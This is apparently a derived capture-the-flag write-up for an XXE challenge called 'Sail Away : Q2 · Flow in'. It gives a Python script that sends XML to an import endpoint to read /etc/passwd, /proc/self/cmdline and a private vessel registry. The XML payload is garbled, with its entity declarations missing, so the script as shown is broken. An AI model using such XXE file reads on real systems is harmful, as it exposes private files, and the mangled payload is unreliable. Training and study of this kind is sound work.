# Sail Away : Q2 · Flow in (150 pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53FC8CCEBABF0983`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: sail-away/02-flow-in.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/sail-away/02-flow-in.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le portail Citadel VTS accepte des routes au format RTZ (XML). Le parser est vulnérable à XXE → lecture de fichiers locaux → registre privé des navires → itinéraire + flag. Flag : <REDACTED_FLAG>

## Concept

Le portail Citadel VTS accepte des routes au format RTZ (XML). Le parser est vulnérable à XXE → lecture de fichiers locaux → registre privé des navires → itinéraire + flag. Flag : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Sail Away : Q2 · Flow in (150 pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit XXE
- Script complet
- Script complet (command 2)

## Tools

python, file

## Phases

### exploitation: Exploit XXE

L'endpoint /api/route/import ingère un fichier RTZ (XML). Pas de filtrage sur les entités externes : La réponse renvoie le contenu du fichier dans le champ note.

Documented artifact:

]>

  
  
    
  
  
    &xxe;

### analysis: Script complet

Sortie :

```python
import json, urllib.request

BASE = "http://172.28.X.2:8080"

RTZ = ('\n'
       ']>\n'
       ''
       ''
       ''
       '&xxe;')

def xxe_read(path):
    body = RTZ.format(path=path).encode()
    req = urllib.request.Request(BASE + "/api/route/import", data=body,
                                 headers={"Content-Type": "application/xml"})
    return json.loads(urllib.request.urlopen(req, timeout=20).read())

# 1. prouver le XXE
assert "root:x:0:0" in xxe_read("/etc/passwd").get("note", "")

# 2. tenter de trouver le chemin du registre privé via /proc
reg = "/srv/vts/data/private_vessels.json"
try:
    dbg = xxe_read("/proc/self/cmdline").get("debug") or {}
    if dbg.get("registry"):
        reg = dbg["registry"]
except Exception:
    pass

# 3. lire le registre et sortir la fiche du RAVN
data = json.loads(xxe_read(reg)["note"])
ravn = next(v for v in data["vessels"] if v.get("id") == "ravn")
v = ravn["voyage"]
print(f"Route: {v['from']} → {v['to']} via {v['via']} (ETA écluse {v['etaLock']})")
print(f"FLAG : {ravn['clearance']}")
```

### analysis: Script complet (command 2)

Sortie :

Documented artifact:
Route: Citadel (TV CTD) → Norhavn (NV HVN) via Écluse Est (Östersluss) (ETA écluse 23:40Z)
FLAG : <REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `sail-away/02-flow-in.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/sail-away/02-flow-in.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
